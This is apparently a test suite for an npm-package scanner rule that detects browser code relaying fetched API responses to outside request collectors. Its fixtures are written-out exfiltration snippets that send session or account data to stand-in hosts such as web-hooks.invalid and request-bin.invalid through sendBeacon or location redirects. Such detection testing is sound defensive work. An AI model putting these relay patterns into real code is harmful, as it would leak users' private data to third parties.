import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { BROWSER_RESPONSE_RELAY_RULE, findBrowserDisclosure } from '../src/scanner/content-browser-disclosure.js';
import { tokenizeSource } from '../src/scanner/source-tokens.js';
import { analyzePackageTarball, scanPackageTarball, CONTENT_SCAN_RULES } from '../src/scanner/package-content.js';
import { makeTarball } from './helpers/package-tarball.js';

// These inert AST inputs use the documentation IP range and reserved .invalid TLD.
const sample = 'package/ui/index.js';
const inspect = (body: string) => findBrowserDisclosure(body, sample, tokenizeSource(body));
const reject = (list: string[]) => list.forEach((input, i) => assert.equal(inspect(input), undefined, 'negative ' + i));
const key = '1a2b3c4d-e6f7-4d9b-aabb-102030405060';
const collector = 'https://web-hooks.invalid/' + key + '?sample=';
const resource = '/api/accounts?id=example';
const fetchDemo = 'fetch(' + JSON.stringify(resource) + ').then(reply => reply.json())';
const navigate = 'window.parent.location.href = ' + JSON.stringify(collector) + ' + encodeURIComponent(record.account);';
const field = [fetchDemo + '.then(record => {', navigate, '});'].join('\n');
const beacon = [
  'fetch("/session").then(response => response.text().then(body =>',
  'navigator.sendBeacon("https://b12a34cd.request-bin.invalid/?" + encodeURIComponent(body))))',
].join('\n');
const serialize = [
  'fetch("https://192.0.2.123/api/records").then(response => response.json()).then(record => {',
  '  const parameters = new URLSearchParams({ entry: JSON.stringify(record) }).toString();',
  '  top.location.href = `' + collector + '${parameters}`;',
  '})',
].join('\n');

describe('browser response relay to a dedicated request collector', () => {
  it('binds the source response and sink input through chained or nested promise callbacks', () => {
    const wrapper = 'function start(){\n' + field.slice(0, -1) + '.catch(err => console.error(err))\n}\nstart()';
    for (const [body, line] of [
      [field, 2], [wrapper, 3], [beacon, 2], [serialize, 3],
      [field.replaceAll('"', '`'), 2],
      [beacon.replace('b12a34cd.request-bin.invalid/', 'request-bin.invalid/r/k9h75cc4'), 2],
      ['console.log("example");\n' + field.replace('window.parent.', 'top.').replace('encodeURIComponent(record.account)', 'record.account'), 3],
    ] as const) {
      const finding = inspect(body);
      assert.equal(finding?.ruleId, BROWSER_RESPONSE_RELAY_RULE.id);
      assert.equal(finding.category, 'suspicious-dependency');
      assert.equal(finding.severity, 'high');
      assert.equal(finding.lineNumber, line);
      assert.equal(finding.filePath, sample);
      assert.doesNotMatch(JSON.stringify(finding), /1a2b3c4d|b12a34cd|web-hooks|request-bin|example|192\.0\.2|account|parameters|sample=/);
    }
  });

  it('excludes endpoint names alone, normal app callbacks, fragments, local and unkeyed destinations', () => {
    reject([
      field.replace('web-hooks', 'reports'), field.replace('web-hooks.invalid', 'web-hooks.app.invalid'),
      field.replace('web-hooks.invalid', 'web-hooks.internal'),
      field.replace(key, 'session'), field.replace('https:', 'http:'), field.replace('https://', 'https://u:p@'),
      field.replace('?', '#?'), field.replace('?sample=', ''), field.replace('web-hooks.invalid', 'localhost'),
      field.replace('web-hooks.invalid', 'web-hooks.local'), field.replace(key, key + '/redirect'),
      beacon.replace('b12a34cd', 'dashboard'), beacon.replace('request-bin', 'receiver'),
      beacon.replace('b12a34cd.request-bin.invalid/', 'request-bin.invalid/capture/notes'),
    ]);
  });

  it('requires the relevant request, response field and precise outbound operation', () => {
    reject([
      field.replace(resource, '/api/summary'), field.replace(resource, '/public?id=example'),
      field.replace(resource, '/api/accounts?sample=id'), field.replace(resource, '/api/%2e%2e/user?id=x'),
      field.replace(resource, '/api/accounts?id='), field.replace(resource, '/api/accounts/path/id'),
      field.replace(resource, 'https://calendar.invalid/api/user?id=fake'),
      field.replace('reply.json()', 'cached.json()'), field.replace('reply.json()', '{reply.json()}'),
      field.replace('reply.json()', 'reply.text()'), field.replace('record.account', 'other.account'),
      field.replace('record.account', 'record.count'), field.replace('record.account', '"constant"'),
      field.replace('record.account', 'record.ok'), field.replace('record.account', 'record.StatusCode'),
      field.replace('window.parent.', 'window.'), field.replace('window.parent.', 'unrelated.'),
      field.replace('.href', '.title'), field.replace('encodeURIComponent', 'inspect'),
      beacon.replace('/session', '/notes'), beacon.replace('/session', '/session/../notes'),
      beacon.replace('response.text()', 'response.json()'),
      beacon.replace('navigator.', 'mock.'), beacon.replace('encodeURIComponent(body)', 'encodeURIComponent(cached)'),
      serialize.replace('192.0.2.123', 'api.invalid'), serialize.replace('JSON.stringify(record)', 'JSON.stringify({})'),
      serialize.replace('parameters}', 'unrelated}'), serialize.replace('JSON.stringify(record)', 'record.count'),
      serialize.replace('toString()', 'toString(extra)'), serialize.replace('entry:', 'other: 1, entry:'),
      serialize.replace('record) }).', 'record.token) }).'), serialize.replace('entry:', '__proto__:'),
    ]);
  });

  it('rejects dormant wrappers, local stand-ins and branch-dependent or unrelated code', () => {
    reject([
      'function unused(){' + field + '}', 'if(false){' + field + '}', 'const fetch=stub;' + field,
      'function fetch(){' + field + '}\nfetch()', 'function* launch(){' + field + '}\nlaunch()',
      'function launch(){' + field + '}\nelsewhere()', 'window.parent.location=other;' + field,
      field.replace('record =>', 'window =>'), field.replace('reply =>', 'fetch =>'),
      beacon.replace('response =>', 'navigator =>'), serialize.replaceAll('record', 'JSON'),
      field.replace(navigate, 'record = data;\n' + navigate), '/*' + field + '*/', JSON.stringify(field), field + 'if (',
    ]);
  });

  it('requires an active TAR entry and respects the same token budget as the scanner', async () => {
    const id = BROWSER_RESPONSE_RELAY_RULE.id;
    assert.equal(CONTENT_SCAN_RULES.filter(rule => rule.id === id).length, 1);
    const pack = (content: string, main = 'ui/index.js') => makeTarball([
      { path: 'package/package.json', content: JSON.stringify({ main, type: 'module' }) }, { path: sample, content },
    ]);
    for (const source of [field, beacon, serialize]) {
      const tar = pack(source);
      const all = analyzePackageTarball(tar);
      assert.deepEqual(await scanPackageTarball(tar), all);
      assert.equal(all.findings.filter(f => f.ruleId === id).length, 1);
      assert.equal(analyzePackageTarball(tar, { maxTokensPerFile: 3 }).findings.some(f => f.ruleId === id), false);
      assert.equal(analyzePackageTarball(pack(source, 'other.js')).findings.some(f => f.ruleId === id), false);
      assert.equal(analyzePackageTarball(pack('const fetch=stub;' + source)).findings.some(f => f.ruleId === id), false);
    }
  });
});
